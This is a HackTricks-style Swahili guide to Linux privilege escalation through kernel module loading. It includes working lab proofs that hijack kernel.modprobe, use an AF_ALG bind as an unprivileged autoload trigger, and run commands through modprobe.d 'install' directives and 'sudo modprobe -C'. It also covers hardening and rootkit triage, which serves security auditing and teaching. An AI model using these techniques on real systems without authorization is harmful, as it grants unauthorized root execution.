# <span class="translation-source-anchor" id="kernel-modules-and-modprobe-abuse"></span>Moduli za Kernel na Matumizi Mabaya ya modprobe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kernel-module-and-module-loading-misconfigurations"></span>Usanidi usio sahihi wa moduli za Kernel na upakiaji wa moduli

Usaidizi wa moduli za Kernel ni eneo lenye athari kubwa wakati wa kukagua uwezekano wa kuongeza mapendeleo kwenye Linux. Usichukulie kila ujumbe kuhusu moduli zisizosainiwa kuwa unaweza kutumiwa vibaya peke yake, bali utumie kujibu maswali ya vitendo.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[8]](#references)[[9]](#references)[[10]](#references)</sup>

- Je, mtumiaji wa sasa anaweza kupakia moduli kupitia `sudo`, uwezo maalum, au njia ya programu saidizi inayoweza kuandikwa?
- Je, upakiaji wa moduli bado umewashwa?
- Je, uthibitishaji wa saini za moduli umezimwa?
- Je, saraka za moduli, faili za moduli au njia za usanidi za `modprobe.d` zinaweza kuandikwa?<sup>[[16]](#references)</sup>
- Je, kumbukumbu za Kernel zinaweza kusomwa ili kuthibitisha kilichotokea?

Ukaguzi wa haraka huanza kwa ukaguzi ufuatao wa hali ya moduli, saini, kumbukumbu na mti wa moduli.<sup>[[1]](#references)[[2]](#references)[[6]](#references)[[8]](#references)</sup>

```bash
uname -a
uname -r
cat /proc/sys/kernel/modules_disabled 2>/dev/null
grep -Eo '(^| )module\.sig_enforce(=[^ ]*)?' /proc/cmdline 2>/dev/null
grep -E '^(CONFIG_STATIC_USERMODEHELPER|CONFIG_STATIC_USERMODEHELPER_PATH)=' "/boot/config-$(uname -r)" 2>/dev/null
grep -E '^(CONFIG_MODULE_SIG|CONFIG_MODULE_SIG_FORCE)=' "/boot/config-$(uname -r)" 2>/dev/null
cat /proc/sys/kernel/dmesg_restrict 2>/dev/null
dmesg 2>/dev/null | grep -Ei 'module|signature|taint|verification'
find /lib/modules/$(uname -r) -type d -writable -ls 2>/dev/null
find /lib/modules/$(uname -r) -type f -name '*.ko*' -writable -ls 2>/dev/null
```

Interpretation:

- `modules_disabled=1` inamaanisha moduli haziwezi kupakiwa wala kuondolewa, na thamani hiyo haiwezi kuwekwa upya kuwa `0` hadi mfumo uwashe upya.<sup>[[1]](#references)</sup>
- `module.sig_enforce=1` kwenye mstari wa amri wa Kernel au `CONFIG_MODULE_SIG_FORCE=y` huhitaji moduli ziwe zimesainiwa ipasavyo; vinginevyo, moduli zisizosainiwa zinaweza kupakiwa na kuacha alama kwenye Kernel.<sup>[[2]](#references)</sup>
- `dmesg_restrict=0` haiweki kizuizi chochote kwa `dmesg`; ikiwa thamani ni `1`, ufikiaji huhitaji `CAP_SYSLOG`.<sup>[[1]](#references)</sup>
- Njia zinazoweza kuandikwa chini ya `/lib/modules/$(uname -r)/` ni hatari kwa sababu `modprobe` hutafuta kwenye mti huo na data ya vitegemezi vyake wakati wa kupakia moduli.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="loading-a-module-and-reading-kernel-output"></span>Kupakia moduli na kusoma matokeo ya Kernel

Ikiwa una ruhusa halali ya kupakia moduli ya ndani, `insmod` huingiza faili halisi ya `.ko` unayotoa. Kitendaji cha init cha moduli huendeshwa wakati wa upakiaji, na ujumbe unaoandikwa kwa `printk()` huenda kwenye bafa ya kumbukumbu ya Kernel, ambayo kwa kawaida husomwa kwa kutumia `dmesg`.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)</sup>

Mtiririko wa chini kabisa wa kazi ya ukaguzi hutumia `modinfo` kukagua metadata, `insmod` na `rmmod` kupakia na kuondoa moduli, `lsmod` kuthibitisha hali ya upakiaji, na `dmesg` kukagua kumbukumbu za Kernel.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
ls -l ./example.ko
modinfo ./example.ko 2>/dev/null
sudo insmod ./example.ko
lsmod | grep -i example
dmesg | tail -n 30
sudo rmmod example
dmesg | tail -n 30
```

Ikiwa `sudo -l` inaruhusu `insmod`, `modprobe` au programu saidizi inayozifunika, ichukulie hali hiyo kuwa muhimu sana: `sudo -l` huorodhesha mapendeleo ya mtumiaji anayeitekeleza, na kupakia moduli ya Kernel huhitaji `CAP_SYS_MODULE`. Tazama [Uwezo maalum wa Linux](../interesting-files-permissions/linux-capabilities.md#cap_sys_module) kwa njia zinazotumia uwezo maalum moja kwa moja.<sup>[[3]](#references)[[9]](#references)[[10]](#references)</sup>

```bash
sudo -l
sudo /sbin/insmod ./example.ko
```

### <span class="translation-source-anchor" id="sudo-allowed-insmod"></span>`insmod` inayoruhusiwa kupitia sudo

Kanuni ya sudo inayomruhusu mtumiaji kuendesha `insmod` si sawa na kuruhusu matumizi ya programu saidizi ya kawaida ya usimamizi. Msimbo wa uanzishaji wa moduli huendeshwa wakati wa kuiingiza, kwa hivyo swali la msingi katika ukaguzi ni iwapo mtumiaji huyu anaweza kuchagua au kurekebisha moduli inayopakiwa.<sup>[[3]](#references)</sup>

Mtiririko wa jumla wa ukaguzi ufuatao hurudia ukaguzi huo wa kuchunguza, kupakia, hali, kumbukumbu na kuondoa kwa moduli inayochunguzwa.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
sudo -l
ls -l ./candidate.ko
modinfo ./candidate.ko 2>/dev/null
sudo /sbin/insmod ./candidate.ko
lsmod | grep -i candidate
dmesg | tail -n 30
sudo /sbin/rmmod candidate
```

Ikiwa mtumiaji anaweza kutoa faili yoyote ya `.ko`, kanuni hiyo inapaswa kuchukuliwa kuwa sawa na kuathiriwa kikamilifu kwa mfumo katika tathmini iliyoidhinishwa. Mbinu salama zaidi ya kiutendaji ni kuepuka kukasimu upakiaji wa moduli kupitia sudo; ikiwa haiwezi kuepukika, weka vizuizi kwa njia mahususi, umiliki, ruhusa, sera ya kusaini na utaratibu wa kuondoa.<sup>[[3]](#references)[[10]](#references)</sup>

Hapa chini kuna chanzo kidogo na Makefile kwa mfano usio na madhara wa ujenzi wa moduli katika maabara inayodhibitiwa; umbo la `make -C /lib/modules/$(uname -r)/build M=$PWD` linafuata mtiririko wa kazi wa kbuild ulioandikwa kwa moduli za nje.<sup>[[5]](#references)[[7]](#references)</sup>

```c
#include <linux/module.h>
#include <linux/kernel.h>

static int __init demo_init(void) {
    printk(KERN_INFO "demo module loaded\n");
    return 0;
}

static void __exit demo_exit(void) {
    printk(KERN_INFO "demo module unloaded\n");
}

module_init(demo_init);
module_exit(demo_exit);
MODULE_LICENSE("GPL");
```

```makefile
obj-m += demo.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

Jenga na upakie katika maabara iliyoidhinishwa pekee; kbuild hujenga moduli ya nje, na amri za kupakia/kuondoa hutumia violesura vya moduli za kernel.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[7]](#references)</sup>

```bash
make
sudo insmod demo.ko
dmesg | tail -n 20
sudo rmmod demo
```

### <span class="translation-source-anchor" id="kernelmodprobe--modprobe_path-abuse-checks"></span>Ukaguzi wa matumizi mabaya ya `kernel.modprobe` / `modprobe_path`

`kernel.modprobe` hutaja programu saidizi ya userspace ambayo kernel hutekeleza kwa maombi ya upakiaji otomatiki wa moduli; sysctl hii huathiri upakiaji otomatiki, si uingizaji wa moduli unaoanzishwa waziwazi. Mshambulizi akifaulu kuibadilisha iwe njia ya programu inayoweza kuandikika na kuchochea ombi la moduli, programu saidizi hiyo huwa njia ya kutekeleza msimbo kwa ruhusa za juu. Kuiweka kuwa mfuatano tupu huzima maombi ya upakiaji otomatiki; ikiwa `CONFIG_STATIC_USERMODEHELPER=y`, thamani isiyo tupu hubatilishwa na njia ya programu saidizi tuli iliyojumuishwa wakati wa ujenzi.<sup>[[1]](#references)</sup>

Angalia njia ya sasa ya programu saidizi kupitia kiolesura cha sysctl cha kernel, na ukague umiliki na hali ya ruhusa za lengwa.<sup>[[1]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
sysctl kernel.modprobe 2>/dev/null
ls -l "$(cat /proc/sys/kernel/modprobe 2>/dev/null)" 2>/dev/null
```

Angalia iwapo sysctl, sheria za sudo zilizokabidhiwa, au uwezo wa faili vinaweza kuathiriwa.<sup>[[1]](#references)[[9]](#references)[[10]](#references)[[15]](#references)</sup>

```bash
ls -l /proc/sys/kernel/modprobe
sudo -l | grep -E 'sysctl|tee|bash|sh|modprobe'
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_sys_module'
```

Mfano ufuatao wa maabara pekee hubadilisha njia ya programu saidizi na kuchochea ombi la upakiaji otomatiki wa moduli lililoandikwa; utumie tu kwenye mfumo uliotengwa na ulioidhinishwa.<sup>[[1]](#references)</sup>

Kwenye kernel za sasa za Linux, usitumie programu tekelezi usiyoijua kama kichocheo cha jumla: upakiaji otomatiki wa moduli za miundo ya faili tekelezi maalum ya zamani uliondolewa katika Linux 6.14, ilhali nyaraka za kernel zinabainisha aina ya mfumo wa faili usiojulikana kama njia ya kuomba upakiaji otomatiki wa moduli.<sup>[[1]](#references)[[11]](#references)</sup>

```bash
# Example only: requires permission to write kernel.modprobe
printf '#!/bin/sh\nid > /tmp/modprobe-helper-ran\n' > /tmp/helper
chmod +x /tmp/helper
echo /tmp/helper | sudo tee /proc/sys/kernel/modprobe

# Trigger a documented module-autoload request (requires mount privilege)
sudo mount -t definitely-not-a-filesystem none /mnt 2>/dev/null || true
cat /tmp/modprobe-helper-ran 2>/dev/null
```

Kwenye mifumo iliyoimarishwa kiusalama, hili linapaswa kushindwa ikiwa ruhusa zinazuia uandishi usio wa upendeleo kwenye `kernel.modprobe`, njia ya programu saidizi haiwezi kuandikiwa, au upakiaji otomatiki wa moduli umezimwa.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="unprivileged-af_alg-autoload-trigger"></span>Kichocheo cha upakiaji otomatiki kupitia AF_ALG bila upendeleo

Kichocheo cha mfumo wa faili hapo juu hutumia `mount` yenye upendeleo.<sup>[[1]](#references)</sup> Pale ambapo soketi za AF_ALG zinapatikana, mpigaji asiye na upendeleo anaweza badala yake kuunganisha soketi moja kwenye aina ambayo haipo kimakusudi.<sup>[[17]](#references)[[18]](#references)</sup> `alg_bind()` kisha huomba `algif-<type>` kupitia `request_module()`, ambayo huita programu saidizi ya moduli iliyosanidiwa.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Hili bado hufanya kazi baada ya kuondolewa kwa upakiaji otomatiki wa miundo ya faili tekelezi isiyojulikana ya zamani katika Linux 6.14 kiotomatiki.<sup>[[11]](#references)[[17]](#references)</sup> Kushindwa kwa `bind()` kunatarajiwa kwa sababu aina hiyo haipo; kagua athari iliyosababishwa na programu saidizi badala ya thamani ya kurejeshwa na soketi.<sup>[[17]](#references)[[18]](#references)</sup>

Katika maabara iliyoidhinishwa, kwanza weka programu saidizi inayodhibitiwa au sheria ya `modprobe.d`, kisha anzisha ombi moja bila `sudo` au `CAP_SYS_MODULE`.<sup>[[17]](#references)[[18]](#references)</sup> Python 3.6+ hukubali jozi ya kuunganisha AF_ALG ya `(type, name)`.<sup>[[20]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe
cat /proc/sys/crypto/af_alg_restrict 2>/dev/null
python3 - <<'PYCODE'
import socket
with socket.socket(socket.AF_ALG, socket.SOCK_SEQPACKET, 0) as s:
    try:
        s.bind(("htprobe", "unused"))
    except OSError as exc:
        print(f"bind returned: {exc}")
PYCODE
```

Njia hii inahitaji soketi ya AF_ALG inayoweza kutumika na `kernel.modprobe` isiyo tupu.<sup>[[1]](#references)[[18]](#references)</sup> Kwenye kernel zilizo na `/proc/sys/crypto/af_alg_restrict`, thamani ya `2` huzima uundaji wa soketi za AF_ALG; thamani ya `1` huzuia algoriti fulani lakini haizuii ombi la aina inayokosekana katika `alg_bind()`.<sup>[[18]](#references)[[21]](#references)</sup> LSM inaweza kukataa ombi la moduli kabla programu saidizi haijaitwa.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="writable-modprobed-configuration-and-sudo-modprobe--c"></span>Usanidi wa `modprobe.d` unaoweza kuandikwa na `sudo modprobe -C`

Kabla ya kutatua moduli, `modprobe` husoma faili za `.conf` kutoka kwenye saraka za usanidi kama vile `/etc/modprobe.d`, `/run/modprobe.d`, `/usr/local/lib/modprobe.d`, `/usr/lib/modprobe.d`, na `/lib/modprobe.d`, kwa mpangilio wa kipaumbele. Faili yenye jina lilelile katika saraka yenye kipaumbele cha juu hufunika faili iliyo kwenye saraka yenye kipaumbele cha chini. Muhimu zaidi, direktivi ya `install <module> <command>` huendesha amri yoyote ya shell **badala ya** kuingiza moduli hiyo. Kwa hiyo, njia ya usanidi inayoweza kuandikwa inaweza kuwa njia ya utekelezaji wa amri unaocheleweshwa, kwa kutumia ruhusa za mpigaji wa baadaye wa `modprobe` mwenye upendeleo; uthibitishaji wa sahihi za moduli za kernel hauhakikishi uhalisi wa amri hii ya userspace.<sup>[[16]](#references)</sup>

Kagua ruhusa za saraka na faili, kisha chunguza usanidi unaotumika. `modprobe -n -v` ni salama kwa kukagua utatuzi, kwa sababu hali ya majaribio haiingizi moduli wala kutekeleza amri ya `install`/`remove`. Pendelea `modprobe -c` badala ya tahajia ya zamani `--showconfig`, ambayo nyaraka za sasa za kmod zimeashiria kuwa itaondolewa baada ya kmod 36.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
for d in /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d /usr/lib/modprobe.d /lib/modprobe.d; do
    [ -e "$d" ] || continue
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
done

grep -RHE '^[[:space:]]*(install|remove|alias|blacklist)[[:space:]]' \
  /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d \
  /usr/lib/modprobe.d /lib/modprobe.d 2>/dev/null
modprobe -c 2>/dev/null | grep -E '^(install|remove|alias|blacklist)[[:space:]]'
modprobe -n -v <module_name>
```

Sheria ya sudo isiyo na vizuizi kwa `modprobe` inaweza kutumiwa vibaya hata pale ambapo faili holela za `.ko` haziwezi kupita uthibitishaji wa sahihi: `-C` huchagua saraka ya usanidi inayodhibitiwa na mshambulizi, ambamo amri ya `install` inaweza kutekelezwa na mchakato ulioanzishwa na sudo.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
# Authorized lab proof for an unrestricted `sudo modprobe` rule
D="$(mktemp -d)"
printf '%s\n' 'install ht_probe /bin/sh -c "id > /tmp/ht-modprobe-id"' > "$D/00-ht.conf"
sudo /sbin/modprobe -C "$D" ht_probe
cat /tmp/ht-modprobe-id
```

Ikiwa saraka ya `modprobe.d` inayoonekana kwa kisaidizi cha kernel inaweza kuandikwa, [kichochezi kilekile cha upakiaji otomatiki cha AF_ALG](#unprivileged-af_alg-autoload-trigger) kinaweza kutekeleza agizo la `install algif-htprobe` mara moja, bila kusubiri msimamizi aite `modprobe`.<sup>[[16]](#references)[[18]](#references)[[19]](#references)</sup> Kwa maabara iliyoidhinishwa, weka amri isiyo na madhara ya kuweka alama katika faili ya `.conf` inayoweza kuandikwa, thibitisha utatuzi kwa `modprobe -n -v algif-htprobe`, kisha endesha kichochezi kilicho hapo juu.<sup>[[8]](#references)[[16]](#references)</sup> `modules_disabled=1` na utekelezaji wa masharti ya sahihi za moduli huzuia uingizaji wa moduli, si amri hii ya `install` ya nafasi ya mtumiaji; thamani tupu ya `kernel.modprobe` au njia ya AF_ALG iliyozuiwa huzuia njia hii ya upakiaji otomatiki.<sup>[[1]](#references)[[2]](#references)[[16]](#references)[[18]](#references)[[19]](#references)</sup>

```bash
printf '%s\n' 'install algif-htprobe /bin/sh -c "id > /tmp/ht-modprobe-id"' > /etc/modprobe.d/zz-htprobe.conf
modprobe -n -v algif-htprobe
# Run the AF_ALG trigger above, then inspect /tmp/ht-modprobe-id.
```

Kwa ajili ya kupunguza hatari, usiruhusu matumizi ya `modprobe` kupitia sudo bila vizuizi vya hoja, hakikisha kila saraka ya usanidi inamilikiwa na root na haiwezi kuandikwa, na kagua maagizo yasiyotarajiwa ya `install`/`remove`. Wakati utaratibu wa usimamizi unaoaminika unahitaji kupuuza maagizo hayo kwa moduli moja, `modprobe --ignore-install` huyapuuza kwa moduli hiyo iliyotajwa, lakini vitegemezi bado vinaweza kuwa na amri zake.<sup>[[8]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="writable-libmodules-review"></span>Ukaguzi wa `/lib/modules` inayoweza kuandikwa

Saraka za moduli zinazoweza kuandikwa zinaweza kuruhusu kubadilisha moduli, kupanda moduli hasidi, au kutumia vibaya upakiaji otomatiki kutegemea jinsi `modprobe` itakavyoendeshwa baadaye; `modprobe` hutafuta katika `/lib/modules/$(uname -r)` na hutumia data yake ya vitegemezi inapotafuta moduli.<sup>[[8]](#references)</sup>

Kagua faili za moduli zinazoweza kuandikwa pamoja na metadata ya vitegemezi/majina mbadala katika mti wa moduli wa toleo la kernel linalotumika.<sup>[[8]](#references)</sup>

```bash
KREL="$(uname -r)"
find "/lib/modules/$KREL" -type d -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f -name '*.ko*' -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f \( -name 'modules.dep' -o -name 'modules.alias' -o -name 'modules.order' \) -writable -ls 2>/dev/null
```

Ukigundua maudhui ya moduli yanayoweza kuandikwa, kagua jinsi `modprobe` inavyotafuta vitegemezi na jinsi `modinfo` inavyoripoti metadata ya moduli.<sup>[[8]](#references)[[12]](#references)</sup>

```bash
modprobe --show-depends <module_name> 2>/dev/null
modinfo <module_name> 2>/dev/null
grep -R "<module_name>" /lib/modules/$(uname -r)/modules.* 2>/dev/null
```

Maelezo ya kujilinda:

- Hakikisha `/lib/modules` inamilikiwa na `root:root` na watumiaji hawawezi kuiandika.<sup>[[8]](#references)</sup>
- Weka `kernel.modules_disabled=1` baada ya kuwasha mfumo pale inapowezekana kiutendaji.<sup>[[1]](#references)</sup>
- Tekeleza uthibitishaji wa sahihi za moduli kwenye mifumo inayohitaji moduli zinazoweza kupakiwa.<sup>[[2]](#references)</sup>
- Fuatilia uandikaji kwenye `/proc/sys/kernel/modprobe`, `/lib/modules`, na saraka za usanidi za `modprobe.d`, pamoja na utekelezaji usiotarajiwa wa `insmod`/`modprobe`.<sup>[[1]](#references)[[8]](#references)[[16]](#references)</sup>



## <span class="translation-source-anchor" id="module-based-rootkit-triage"></span>Uchunguzi wa awali wa rootkit inayotumia moduli

Moduli hasidi inaweza kuingilia simu za mfumo, mitazamo ya VFS au `/proc`, njia za mtandao, au ukaguzi wa vitambulisho ili kuficha michakato na faili, kuelekeza upya trafiki, au kunasa siri. Inaweza pia kujiondoa kwenye orodha ya moduli inayoonyeshwa na `lsmod`. Uendelevu unaweza kutokana na majina mbadala au sheria za install za `modprobe.d`, `/etc/modules-load.d`, kitengo cha systemd, maudhui ya initramfs, au kubadilisha faili halali ya `.ko`. Matokeo ya kawaida ya `lsmod` ni ushahidi muhimu, lakini uvamizi wa kiwango cha kernel unaweza kufanya orodha zinazotolewa na kernel zisiwe za kuaminika. Linganisha moduli zilizopakiwa, faili zilizo kwenye diski, usanidi wa kuwasha, kumbukumbu za upakiaji wa moduli, na telemetry ya nje inayoaminika.

```bash
cat /proc/modules
lsmod
find /lib/modules/"$(uname -r)" -type f -name '*.ko*' -ls 2>/dev/null
grep -R -nE '^(install|softdep|blacklist|options) ' /etc/modprobe.d /run/modprobe.d /usr/lib/modprobe.d 2>/dev/null
find /etc/modules-load.d /usr/lib/modules-load.d -maxdepth 1 -type f -print 2>/dev/null
journalctl -k -b | grep -Ei 'module|taint|signature|lockdown'
cat /proc/sys/kernel/tainted
```

Kagua majina ya moduli, njia, vitegemezi, sahihi na nyakati za kupakia zisizotarajiwa. Ujumbe kuhusu uchafuzi wa kernel na moduli zisizotiwa sahihi ni dalili za kuchunguza, si uthibitisho wa rootkit. Ikiwa unashuku kuwepo kwa rootkit, kusanya ushahidi kutoka kwenye picha inayoaminika au mazingira ya urejeshaji kabla ya kutegemea matokeo ya kernel inayoendesha. Ukurasa wa [tathmini ya udhaifu wa kernel](kernel-vulnerability-assessment.md) unaeleza usanidi na uwezekano wa ufichuzi wa taarifa za uchunguzi, ikiwemo tracefs na vitu vya BPF vilivyobandikwa.



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Nyaraka za /proc/sys/kernel/ — Nyaraka za Kernel ya Linux](https://docs.kernel.org/admin-guide/sysctl/kernel.html)
- [2] [Kituo cha kutia sahihi moduli za kernel — Nyaraka za Kernel ya Linux](https://www.kernel.org/doc/html/latest/admin-guide/module-signing.html)
- [3] [init_module(2) — Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man2/init_module.2.html)
- [4] [insmod(8) — Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/insmod.8.html)
- [5] [Misingi ya viendeshi — Nyaraka za Kernel ya Linux](https://docs.kernel.org/driver-api/basics.html)
- [6] [Kuweka kumbukumbu za ujumbe kwa kutumia printk — Nyaraka za Kernel ya Linux](https://docs.kernel.org/core-api/printk-basics.html)
- [7] [Kuunda moduli za nje — Nyaraka za Kernel ya Linux](https://docs.kernel.org/kbuild/modules.html)
- [8] [modprobe(8) — Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [9] [sudo(8) — Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [10] [capabilities(7) — Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [11] [Unganisha lebo 'execve-v6.14-rc1' — torvalds/linux](https://github.com/torvalds/linux/commit/fadc3ed9ce1cd9ecc5c8be8875f7ec11ab3a7ebe)
- [12] [modinfo(8) — Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/modinfo.8.html)
- [13] [lsmod(8) — Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/lsmod.8.html)
- [14] [rmmod(8) — Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/rmmod.8.html)
- [15] [getcap(8) — Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [16] [modprobe.d(5) — Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man5/modprobe.d.5.html)
- [17] [Kufufua Mbinu ya modprobe_path: Kukwepa Kiraka cha search_binary_handler() — Theori](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
- [18] [Kuunganisha AF_ALG na ombi la moduli — Msimbo chanzo wa kernel ya Linux](https://github.com/torvalds/linux/blob/master/crypto/af_alg.c)
- [19] [Uanzishaji wa msaidizi wa moduli — Msimbo chanzo wa kernel ya Linux](https://github.com/torvalds/linux/blob/master/kernel/module/kmod.c)
- [20] [socket — Nyaraka za Python](https://docs.python.org/3/library/socket.html)
- [21] [/proc/sys/crypto/ — Nyaraka za kinu cha Linux](https://docs.kernel.org/admin-guide/sysctl/crypto.html)
{{#include ../../banners/hacktricks-training.md}}
